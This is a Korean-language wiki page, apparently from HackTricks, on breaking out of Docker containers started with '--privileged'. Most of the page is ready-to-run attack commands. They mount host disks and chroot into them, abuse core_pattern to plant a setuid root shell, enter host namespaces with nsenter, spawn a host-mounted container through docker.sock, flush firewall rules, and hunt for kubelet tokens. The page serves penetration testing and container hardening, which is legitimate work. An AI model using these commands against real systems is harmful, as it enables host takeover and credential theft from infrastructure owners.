# <span class="translation-source-anchor" id="escaping-from---privileged-containers"></span>`--privileged` 컨테이너에서 탈출하기

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

`--privileged`로 시작한 컨테이너는 권한을 한두 개 더 추가한 일반 컨테이너와 다릅니다. 실제로는 `--privileged`가 위험한 호스트 리소스로부터 워크로드를 보호하는 기본 런타임 보호 기능 여러 가지를 제거하거나 약화합니다. 정확한 효과는 런타임과 호스트에 따라 다르지만, Docker에서는 일반적으로 다음과 같은 결과가 나타납니다.

- 모든 기능(capability)이 부여됩니다
- 장치 cgroup 제한이 해제됩니다
- 많은 커널 파일 시스템이 더 이상 읽기 전용으로 마운트되지 않습니다
- 기본적으로 마스킹된 procfs 경로가 사라집니다
- seccomp 필터링이 비활성화됩니다
- AppArmor 격리가 비활성화됩니다
- SELinux 격리가 비활성화되거나 훨씬 더 광범위한 레이블로 대체됩니다

중요한 점은 권한이 높은 컨테이너는 보통 정교한 커널 익스플로잇이 **필요하지 않다**는 것입니다. 많은 경우 호스트 장치, 호스트에 연결된 커널 파일 시스템 또는 런타임 인터페이스와 직접 상호작용한 뒤 호스트 셸로 이동할 수 있습니다.

## <span class="translation-source-anchor" id="what---privileged-does-not-automatically-change"></span>`--privileged`가 자동으로 변경하지 않는 것

`--privileged`는 호스트 PID, 네트워크, IPC 또는 UTS 네임스페이스에 자동으로 참여하게 **하지 않습니다** . 권한이 높은 컨테이너도 여전히 자체 네임스페이스를 사용할 수 있습니다. 따라서 일부 탈출 경로에는 다음과 같은 추가 조건이 필요합니다.

- 호스트 바인드 마운트
- 호스트 PID 공유
- 호스트 네트워킹
- 호스트 장치가 표시됨
- 쓰기 가능한 proc/sys 인터페이스

실제 잘못된 구성에서는 이러한 조건이 충족되기 쉬운 경우가 많지만, 개념적으로는 `--privileged` 자체와 별개의 문제입니다.

## <span class="translation-source-anchor" id="escape-paths"></span>탈출 경로

### <span class="translation-source-anchor" id="1-mount-the-host-disk-through-exposed-devices"></span>1. 노출된 장치를 통해 호스트 디스크 마운트하기

권한이 높은 컨테이너에서는 일반적으로 `/dev` 아래에 훨씬 더 많은 장치 노드가 표시됩니다. 호스트 블록 장치가 보인다면, 가장 간단한 탈출 방법은 해당 장치를 마운트하고 호스트 파일 시스템으로 `chroot`하는 것입니다.

```bash
ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null
mkdir -p /mnt/hostdisk
mount /dev/sda1 /mnt/hostdisk 2>/dev/null || mount /dev/vda1 /mnt/hostdisk 2>/dev/null
ls -la /mnt/hostdisk
chroot /mnt/hostdisk /bin/bash 2>/dev/null
```

루트 파티션이 명확하지 않다면 먼저 블록 장치 배치를 열거합니다:

```bash
fdisk -l 2>/dev/null
blkid 2>/dev/null
debugfs /dev/sda1 2>/dev/null
```

실행 가능한 방법이 `chroot` 대신 쓰기 가능한 호스트 마운트에 setuid 헬퍼를 심는 것이라면, 모든 파일 시스템이 setuid 비트를 지원하는 것은 아니라는 점을 기억하세요. 호스트 측에서 간단히 지원 여부를 확인하려면 다음을 실행합니다:

```bash
mount | grep -v "nosuid"
```

이는 `nosuid` 파일 시스템 아래의 쓰기 가능한 경로가 고전적인 "setuid 셸을 심고 나중에 실행하는" 작업 흐름에 그다지 유용하지 않기 때문에 중요합니다.

여기서 악용되는 약화된 보호 기능은 다음과 같습니다:

- 장치 전체에 대한 노출
- 광범위한 기능 권한, 특히 `CAP_SYS_ADMIN`

관련 페이지:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="2-mount-or-reuse-a-host-bind-mount-and-chroot"></span>2. 호스트 바인드 마운트 마운트 또는 재사용, 그리고 `chroot`

호스트 루트 파일 시스템이 이미 컨테이너 내부에 마운트되어 있거나, 컨테이너에 권한이 있어 필요한 마운트를 만들 수 있다면, 호스트 셸을 얻는 데 `chroot`만 한 번 거치면 되는 경우가 많습니다:

```bash
mount | grep -E ' /host| /mnt| /rootfs'
ls -la /host 2>/dev/null
chroot /host /bin/bash 2>/dev/null || /host/bin/bash -p
```

호스트 루트 바인드 마운트가 없지만 호스트 저장소에 접근할 수 있다면 하나 만듭니다:

```bash
mkdir -p /tmp/host
mount --bind / /tmp/host
chroot /tmp/host /bin/bash 2>/dev/null
```

이 방법은 다음을 악용합니다:

- 완화된 마운트 제한
- 전체 기능 권한
- MAC 격리 부재

관련 페이지:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/apparmor.md
{{#endref}}

{{#ref}}
protections/selinux.md
{{#endref}}

### <span class="translation-source-anchor" id="3-abuse-writable-procsys-or-sys"></span>3. 쓰기 가능한 `/proc/sys` 또는 `/sys` 악용

`--privileged`의 주요 결과 중 하나는 procfs와 sysfs 보호 기능이 크게 약화된다는 것입니다. 이로 인해 일반적으로 가려져 있거나 읽기 전용으로 마운트되는, 호스트에 영향을 미치는 커널 인터페이스가 노출될 수 있습니다.

전형적인 예는 `core_pattern`입니다:<sup>[[1]](#references)</sup>

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

그 밖에 중요도가 높은 경로는 다음과 같습니다:

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50
```

이 방법은 다음을 악용합니다:

- 마스킹된 경로의 부재
- 읽기 전용 시스템 경로의 부재

관련 페이지:

{{#ref}}
protections/masked-paths.md
{{#endref}}

{{#ref}}
protections/read-only-paths.md
{{#endref}}

### <span class="translation-source-anchor" id="4-use-full-capabilities-for-mount--or-namespace-based-escape"></span>4. 마운트 또는 네임스페이스 기반 탈출에 전체 기능 권한 사용

권한이 있는 컨테이너에는 일반 컨테이너에서 보통 제거되는 기능이 부여됩니다. 여기에는 `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`, `CAP_SYS_MODULE`, `CAP_NET_ADMIN` 등이 포함됩니다. 다른 노출된 공격 표면이 하나라도 있으면, 이를 통해 로컬에서 발판을 확보한 뒤 호스트 탈출까지 이어지는 경우가 많습니다.

간단한 예로 추가 파일 시스템을 마운트하고 네임스페이스에 진입하는 방법이 있습니다.

```bash
capsh --print | grep cap_sys_admin
which nsenter
nsenter -t 1 -m -u -n -i -p sh 2>/dev/null || echo "host namespace entry blocked"
```

호스트 PID도 공유되는 경우, 단계는 더욱 간단해집니다.

```bash
ps -ef | head -n 50
nsenter -t 1 -m -u -n -i -p /bin/bash
```

이 방법은 다음을 악용합니다.

- 기본 권한 컨테이너 기능 세트
- 선택적 호스트 PID 공유

관련 페이지:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/pid-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="5-escape-through-runtime-sockets"></span>5. 런타임 소켓을 통한 탈출

권한이 있는 컨테이너에서는 호스트 런타임 상태나 소켓에 접근할 수 있는 경우가 많습니다. Docker, containerd 또는 CRI-O 소켓에 접근할 수 있다면, 런타임 API를 사용해 호스트에 접근할 수 있는 두 번째 컨테이너를 실행하는 것이 가장 간단한 방법인 경우가 많습니다.

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
docker -H unix:///var/run/docker.sock run --rm -it -v /:/mnt ubuntu chroot /mnt bash 2>/dev/null
```

containerd의 경우:

```bash
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
```

이 방법은 다음을 악용합니다.

- 권한 있는 런타임 노출
- 런타임 자체를 통해 생성한 호스트 바인드 마운트

관련 페이지:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

### <span class="translation-source-anchor" id="6-remove-network-isolation-side-effects"></span>6. 네트워크 격리 부작용 제거

`--privileged`만으로 호스트 네트워크 네임스페이스에 참여하게 되는 것은 아닙니다. 하지만 컨테이너에 `--network=host`가 설정되어 있거나 다른 방식으로 호스트 네트워크에 접근할 수 있다면, 전체 네트워크 스택을 변경할 수 있습니다.

```bash
capsh --print | grep cap_net_admin
ip addr
ip route
iptables -S 2>/dev/null || nft list ruleset 2>/dev/null
ip link set lo down 2>/dev/null
iptables -F 2>/dev/null
```

이 방법으로 항상 호스트 셸에 직접 접근할 수 있는 것은 아니지만, 서비스 거부, 트래픽 가로채기 또는 루프백에서만 접근 가능한 관리 서비스에 대한 접근이 가능해질 수 있습니다.

관련 페이지:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/network-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="7-read-host-secrets-and-runtime-state"></span>7. 호스트 비밀 정보 및 런타임 상태 읽기

깔끔한 셸 탈출이 즉시 가능하지 않더라도, 권한이 있는 컨테이너에는 호스트 비밀 정보, kubelet 상태, 런타임 메타데이터 및 인접 컨테이너의 파일 시스템을 읽기에 충분한 권한이 있는 경우가 많습니다.

```bash
find /var/lib /run /var/run -maxdepth 3 -type f 2>/dev/null | head -n 100
find /var/lib/kubelet -type f -name token 2>/dev/null | head -n 20
find /var/lib/containerd -type f 2>/dev/null | head -n 50
```

`/var`가 호스트에 마운트되어 있거나 런타임 디렉터리에 접근할 수 있다면, 호스트 셸을 얻기 전에도 이를 통해 측면 이동을 하거나 클라우드/Kubernetes 자격 증명을 탈취할 수 있습니다.

관련 페이지:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="checks"></span>점검

다음 명령어는 권한이 있는 컨테이너에서 즉시 사용할 수 있는 탈출 경로가 무엇인지 확인하기 위한 것입니다.

```bash
capsh --print                                    # Confirm the expanded capability set
mount | grep -E '/proc|/sys| /host| /mnt'        # Check for dangerous kernel filesystems and host binds
ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null   # Check for host block devices
grep Seccomp /proc/self/status                   # Confirm seccomp is disabled
cat /proc/self/attr/current 2>/dev/null          # Check whether AppArmor/SELinux confinement is gone
find / -maxdepth 3 -name '*.sock' 2>/dev/null    # Look for runtime sockets
```

여기서 주목할 점:

- 전체 권한 세트, 특히 `CAP_SYS_ADMIN`
- 쓰기 가능한 proc/sys 노출
- 호스트 장치가 보임
- seccomp 및 MAC 격리가 누락됨
- 런타임 소켓 또는 호스트 루트 바인드 마운트

이 중 하나만 있어도 침해 후 공격을 수행하기에 충분할 수 있습니다. 여러 항목이 함께 있으면 보통 컨테이너에서 명령 한두 번만으로 호스트를 장악할 수 있다는 뜻입니다.

## <span class="translation-source-anchor" id="related-pages"></span>관련 페이지

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/seccomp.md
{{#endref}}

{{#ref}}
protections/apparmor.md
{{#endref}}

{{#ref}}
protections/selinux.md
{{#endref}}

{{#ref}}
protections/masked-paths.md
{{#endref}}

{{#ref}}
protections/read-only-paths.md
{{#endref}}

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
protections/namespaces/pid-namespace.md
{{#endref}}

{{#ref}}
protections/namespaces/network-namespace.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [재미로 특권 컨테이너 탈출하기](https://pwning.systems/posts/escaping-containers-for-fun/)

{{#include ../../../banners/hacktricks-training.md}}
